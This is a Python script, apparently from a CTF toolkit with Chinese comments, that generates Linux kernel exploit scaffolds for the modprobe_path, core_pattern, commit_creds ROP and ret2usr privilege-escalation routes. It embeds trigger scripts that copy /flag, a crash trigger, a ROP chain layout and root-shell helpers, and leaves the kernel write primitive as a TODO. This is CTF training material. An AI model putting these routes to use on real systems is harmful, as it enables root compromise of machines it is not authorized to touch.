#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""kernel_exp_template.py — 按利用路线生成内核题 exp.c / Makefile / notes.md（2.1.0-beta4）。

支持路线：auto / modprobe_path / core_pattern / commit_creds / ret2usr。
只生成可编译的用户态脚手架与注释提示，不包含可自动提权的完整利用，不执行目标、不联网。
"""
from __future__ import annotations

import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from kernel_common import write_json  # noqa: E402

ROUTES = {
    "modprobe_path": {
        "title": "modprobe_path 覆写（通用任意写路线）",
        "steps": [
            "确认 /proc/sys/kernel/modprobe 可被任意写原语覆盖为目标路径（如 /tmp/x）",
            "在用户态准备 /tmp/x：chmod 777 /flag; cat /flag > /tmp/flag",
            "写入 4 字节非法文件（\\xff\\xff\\xff\\xff）触发 call_usermodehelper",
            "读取 /tmp/flag；若启用了 STATIC_USERMODEHELPER 则改走 core_pattern 或 ROP",
        ],
        "c_body": r'''
/* 路线：modprobe_path 覆写
 * 1) 用题目给的任意写/越界写原语把 modprobe_path 改成 "/tmp/x"
 * 2) 先执行本程序的 setup_modprobe_trigger() 写脚本和非法文件
 * 3) 触发后读取 /tmp/flag
 */
static int write_text(const char *path, const char *text, int mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return -1;
    size_t n = strlen(text);
    ssize_t w = write(fd, text, n);
    close(fd);
    return w == (ssize_t)n ? 0 : -1;
}

static void setup_modprobe_trigger(void)
{
    write_text("/tmp/x", "#!/bin/sh\nchmod 777 /flag\ncat /flag > /tmp/flag\nchmod 777 /tmp/flag\n", 0755);
    int fd = open("/tmp/trigger", O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd >= 0) {
        const unsigned char bad[4] = {0xff, 0xff, 0xff, 0xff};
        (void)write(fd, bad, sizeof(bad));
        close(fd);
    }
    chmod("/tmp/trigger", 0755);
}

static void trigger_and_read_flag(void)
{
    system("/tmp/trigger 2>/dev/null");
    usleep(200000);
    system("cat /tmp/flag 2>/dev/null");
}

static void kernel_primitive_todo(void)
{
    /* TODO: 在这里调用题目的漏洞原语，把 modprobe_path 覆写为 "/tmp/x"。
     * 常见做法：越界写 / 任意写 / pipe_buffer 脏页写 / msg_msg 任意写。
     */
    printf("[*] TODO: 用漏洞把 modprobe_path 覆写为 \"/tmp/x\"\n");
}
''',
        "main_calls": "pin_cpu0();\n    setup_modprobe_trigger();\n    kernel_primitive_todo();\n    trigger_and_read_flag();",
    },
    "core_pattern": {
        "title": "core_pattern 管道处理程序（任意写路线）",
        "steps": [
            "将 /proc/sys/kernel/core_pattern 覆写为 |/tmp/x（或 |/tmp/x %P）",
            "准备 /tmp/x 脚本复制 /flag 到 /tmp/flag",
            "构造崩溃子进程触发 coredump，内核会以 root 执行 core_pattern 管道",
            "读取 /tmp/flag；注意部分内核需要 core ulimit 非 0",
        ],
        "c_body": r'''
/* 路线：core_pattern 覆写
 * 适用：禁用了 modprobe 路径（STATIC_USERMODEHELPER）或任意写目标更适合 core_pattern。
 */
static int write_text(const char *path, const char *text, int mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);
    if (fd < 0) return -1;
    size_t n = strlen(text);
    ssize_t w = write(fd, text, n);
    close(fd);
    return w == (ssize_t)n ? 0 : -1;
}

static void setup_core_trigger(void)
{
    write_text("/tmp/x", "#!/bin/sh\nchmod 777 /flag\ncat /flag > /tmp/flag\nchmod 777 /tmp/flag\n", 0755);
}

static void trigger_and_read_flag(void)
{
    struct rlimit rl = {RLIM_INFINITY, RLIM_INFINITY};
    setrlimit(RLIMIT_CORE, &rl);
    pid_t p = fork();
    if (p == 0) {
        /* 触发段错误，让内核执行 core_pattern 管道 */
        *(volatile int *)0 = 0;
        _exit(1);
    }
    if (p > 0) waitpid(p, NULL, 0);
    usleep(200000);
    system("cat /tmp/flag 2>/dev/null");
}

static void kernel_primitive_todo(void)
{
    /* TODO: 用漏洞原语把 core_pattern 覆写为 "|/tmp/x" */
    printf("[*] TODO: 用漏洞把 core_pattern 覆写为 \"|/tmp/x\"\n");
}
''',
        "main_calls": "pin_cpu0();\n    setup_core_trigger();\n    kernel_primitive_todo();\n    trigger_and_read_flag();",
    },
    "commit_creds": {
        "title": "内核 ROP / commit_creds(prepare_kernel_cred(0))",
        "steps": [
            "确认 KASLR 泄露（dmesg/oops/堆指针）与 KPTI 开关，准备 swapgs; iretq 或 KPTI trampoline 返回帧",
            "在 vmlinux 中取 pop rdi; ret / mov rdi, rax; ret / prepare_kernel_cred / commit_creds / swapgs; ret / iretq 地址",
            "用题目越界写/栈溢出构造 ROP 链，保存用户态 cs/ss/rsp/rflags 与返回 rip",
            "返回用户态后执行 get_shell() 读取 /flag；失败先用 kernel_chain_plan 核对布局",
        ],
        "c_body": r'''
/* 路线：内核 ROP → commit_creds(prepare_kernel_cred(0))
 * 适用于 SMEP/SMAP/KPTI 全开、但没有直接任意写/控制流劫持的题。
 */
static unsigned long user_cs, user_ss, user_sp, user_rflags;

static void save_state(void)
{
#if defined(__x86_64__)
    __asm__ volatile(
        "mov %%cs, %0\n"
        "mov %%ss, %1\n"
        "mov %%rsp, %2\n"
        "pushfq\n"
        "pop %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_sp), "=r"(user_rflags)
        :
        : "memory");
#else
    user_cs = user_ss = user_sp = user_rflags = 0;
#endif
}

static void get_shell(void)
{
    /* 返回用户态后以 root 执行的收尾代码 */
    system("id; cat /flag 2>/dev/null; cat /root/flag 2>/dev/null");
    _exit(0);
}

static void build_rop_chain_todo(void)
{
    /* TODO: 用漏洞把以下 qword 布局写入内核栈/可写区（地址均需加 KASLR 基址）：
     *   pop_rdi_ret
     *   0
     *   prepare_kernel_cred
     *   mov_rdi_rax_ret
     *   commit_creds
     *   swapgs_ret 或 kpti_trampoline
     *   iretq
     *   (unsigned long)get_shell
     *   user_cs
     *   user_rflags
     *   user_sp
     *   user_ss
     * 可用 kernel_gadget_scan / kernel_chain_plan 计算并核对布局。
     */
    printf("[*] TODO: 构造 ROP 链并触发，user_cs=0x%lx sp=0x%lx flags=0x%lx\n",
           user_cs, user_sp, user_rflags);
}
''',
        "main_calls": "pin_cpu0();\n    save_state();\n    build_rop_chain_todo();",
    },
    "ret2usr": {
        "title": "ret2usr（仅 SMEP/SMAP 关闭时）",
        "steps": [
            "确认内核启动参数/CPU 未启用 SMEP 与 SMAP（nosmep nosmap 或 CPU 不支持）",
            "确定 commit_creds / prepare_kernel_cred 地址（无 KASLR 直接用 vmlinux 符号）",
            "把用户态回调/伪造结构体指针交给内核漏洞触发执行（如 hijack 函数指针）",
            "回调中调用 commit_creds(prepare_kernel_cred(0)) 并返回用户态读 /flag；SMEP 开启时此路线会被拦截",
        ],
        "c_body": r'''
/* 路线：ret2usr（仅当 SMEP/SMAP 关闭）
 * 内核直接执行用户态地址上的回调时，需要保证该页已映射且不会被回收。
 */
typedef int (*commit_fn)(void *);
typedef void *(*prepare_fn)(void *);

static int win_callback(void *unused)
{
    /* TODO: 把下面地址替换为题目内核的 commit_creds / prepare_kernel_cred（可加 KASLR 基址）。
     * 回调在用户态页上执行（SMEP 关闭时内核可执行用户页）。
     */
    (void)unused;
    commit_fn commit_creds = (commit_fn)0xffffffff81000000UL;       /* TODO: 填写地址 */
    prepare_fn prepare_kernel_cred = (prepare_fn)0xffffffff81000001UL; /* TODO: 填写地址 */
    /* 注意：这里仅作占位说明，真正的 ret2usr 需要把用户函数指针交给内核漏洞。
     * 不要在未替换地址前调用下面两行。
     */
    /* commit_creds(prepare_kernel_cred(0)); */
    (void)commit_creds;
    (void)prepare_kernel_cred;
    return 0;
}

static void ret2usr_todo(void)
{
    /* TODO: 把 win_callback 的用户态地址写入内核会调用的函数指针（如 tty_operations / ptmx / 自定义 ioctl） */
    printf("[*] TODO: 通过漏洞劫持内核函数指针到用户态回调 %p（确认 SMEP/SMAP 已关闭）\n",
           (void *)win_callback);
}
''',
        "main_calls": "pin_cpu0();\n    ret2usr_todo();",
    },
}


def _state(v):
    """把 on/off/true/false 等事实值归一为 on/off/unknown。"""
    s = str(v or "unknown").strip().lower()
    if s in ("on", "true", "1", "yes", "y"):
        return "on"
    if s in ("off", "false", "0", "no", "n"):
        return "off"
    return s or "unknown"


def pick_route(a):
    route = (a.route or "auto").strip().lower()
    if route != "auto":
        return route
    if _state(a.smep) == "off" and _state(a.smap) == "off":
        return "ret2usr"
    if _state(a.static_umh) == "on":
        return "core_pattern"
    return "modprobe_path"


def main():
    ap = argparse.ArgumentParser(description="CTFkit 内核题利用模板生成")
    ap.add_argument("--route", default="auto",
                    help="路线：auto/modprobe_path/core_pattern/commit_creds/ret2usr（可自定义）")
    ap.add_argument("--arch", default="amd64", help="架构 amd64/i386")
    ap.add_argument("--kaslr", default="unknown", help="KASLR 状态 on/off/unknown（支持自定义）")
    ap.add_argument("--smep", default="unknown", help="SMEP 状态 on/off/unknown")
    ap.add_argument("--smap", default="unknown", help="SMAP 状态 on/off/unknown")
    ap.add_argument("--kpti", default="unknown", help="KPTI 状态 on/off/unknown")
    ap.add_argument("--static-umh", default="unknown", help="STATIC_USERMODEHELPER on/off/unknown")
    ap.add_argument("--out-dir", default="scripts/kernel_exp", help="输出目录（默认 scripts/kernel_exp）")
    ap.add_argument("--json", action="store_true", help="输出 JSON")
    a = ap.parse_args()

    route = pick_route(a)
    if route not in ROUTES:
        err = {"ok": False, "error": f"不支持的路线 {route}；可选：auto/modprobe_path/core_pattern/commit_creds/ret2usr"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2
    meta = ROUTES[route]

    out_dir = os.path.abspath(a.out_dir or "scripts/kernel_exp")
    try:
        os.makedirs(out_dir, exist_ok=True)
    except OSError as e:
        err = {"ok": False, "error": f"无法创建输出目录 {out_dir}：{e}"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2

    banner = (
        "/*\n"
        f" * CTFkit kernel exploit scaffold — route: {route} ({meta['title']})\n"
        f" * arch={a.arch} kaslr={a.kaslr} smep={a.smep} smap={a.smap} kpti={a.kpti} static_umh={a.static_umh}\n"
        " * 仅生成可编译的用户态脚手架，漏洞原语与内核地址需按题目补全。\n"
        " */\n"
    )
    common_top = r'''#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

static void pin_cpu0(void)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(0, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0) {
        /* 容器/沙箱内可能失败，不影响模板编译 */
    }
}

'''
    c_code = banner + common_top + meta["c_body"].lstrip("\n") + r'''
int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[*] CTFkit kernel scaffold: ''' + route + r'''\n");
    ''' + meta["main_calls"] + r'''
    return 0;
}
'''

    makefile = (
        "# CTFkit kernel exploit scaffold\n"
        "CC ?= gcc\n"
        "CFLAGS ?= -O2 -static -no-pie -Wall\n"
        "TARGET ?= exp\n\n"
        "all: $(TARGET)\n\n"
        "$(TARGET): exp.c\n"
        "\t$(CC) $(CFLAGS) -o $@ $<\n\n"
        "clean:\n"
        "\trm -f $(TARGET) exp\n"
    )

    notes_lines = [
        f"# CTFkit 内核题脚手架（{route}）",
        "",
        f"- 路线：`{route}` — {meta['title']}",
        f"- 保护：KASLR={a.kaslr} / SMEP={a.smep} / SMAP={a.smap} / KPTI={a.kpti} / STATIC_USERMODEHELPER={a.static_umh}",
        "",
        "## 步骤",
    ]
    for i, s in enumerate(meta["steps"], 1):
        notes_lines.append(f"{i}. {s}")
    notes_lines += [
        "",
        "## 配合工具",
        "",
        "- `kernel_triage` / `kernel_rootfs_scan`：确认镜像、rootfs `/init`、`/flag` 路径与保护",
        "- `kernel_exploit_plan`：对比 ret2usr / ROP / modprobe_path / core_pattern 路线",
        "- `kernel_qemu_launch` 生成 `run.sh` 与 `kernel.gdb`，本地起 QEMU 验证",
        "- `kernel_gadget_scan` / `kernel_chain_plan`：补齐内核 ROP gadget 与布局",
        "",
        "## 编译",
        "",
        "```sh",
        "make",
        "```",
        "",
        "> 说明：脚手架只含可编译的用户态辅助代码与 TODO，不包含自动提权逻辑；请在本地授权靶场中补全并验证。",
        "",
    ]

    exp_c = os.path.join(out_dir, "exp.c")
    make_path = os.path.join(out_dir, "Makefile")
    notes_path = os.path.join(out_dir, "notes.md")
    try:
        with open(exp_c, "w", encoding="utf-8", newline="\n") as f:
            f.write(c_code)
        with open(make_path, "w", encoding="utf-8", newline="\n") as f:
            f.write(makefile)
        with open(notes_path, "w", encoding="utf-8", newline="\n") as f:
            f.write("\n".join(notes_lines))
    except OSError as e:
        err = {"ok": False, "error": f"写入模板失败：{e}"}
        if a.json:
            write_json(err)
        else:
            print(f"[-] {err['error']}")
        return 2

    def disp(p):
        try:
            rel = os.path.relpath(p, os.getcwd()).replace("\\", "/")
            return rel if not rel.startswith("..") else p
        except ValueError:
            return p

    summary = f"内核利用模板：路线 {route}（{meta['title']}）→ {disp(exp_c)} + Makefile + notes.md"
    out = {
        "ok": True,
        "route": route,
        "title": meta["title"],
        "arch": a.arch,
        "protections": {"kaslr": a.kaslr, "smep": a.smep, "smap": a.smap, "kpti": a.kpti},
        "static_usermodehelper": a.static_umh,
        "exp_path": disp(exp_c),
        "makefile_path": disp(make_path),
        "notes_path": disp(notes_path),
        "files": {"exp_c": disp(exp_c), "makefile": disp(make_path), "notes": disp(notes_path)},
        "steps": meta["steps"],
        "summary": summary,
        "hints": [
            "先 `make` 检查模板可编译，再把 TODO 替换为题目漏洞原语与真实内核地址",
            "SMEP/SMAP 开启时不要走 ret2usr；可用 kernel_exploit_plan 对比路线",
        ],
    }
    if a.json:
        write_json(out)
    else:
        print("KernelExpTemplate")
        print(f"[+] {summary}")
        for i, s in enumerate(meta["steps"], 1):
            print(f"    {i}. {s}")
        print(f"[+] 文件：{exp_c}")
        print(f"[+] 文件：{make_path}")
        print(f"[+] 文件：{notes_path}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        if "--json" in sys.argv:
            write_json({"ok": False, "error": str(e)})
        else:
            print(f"[-] 错误: {e}", file=sys.stderr)
        sys.exit(2)
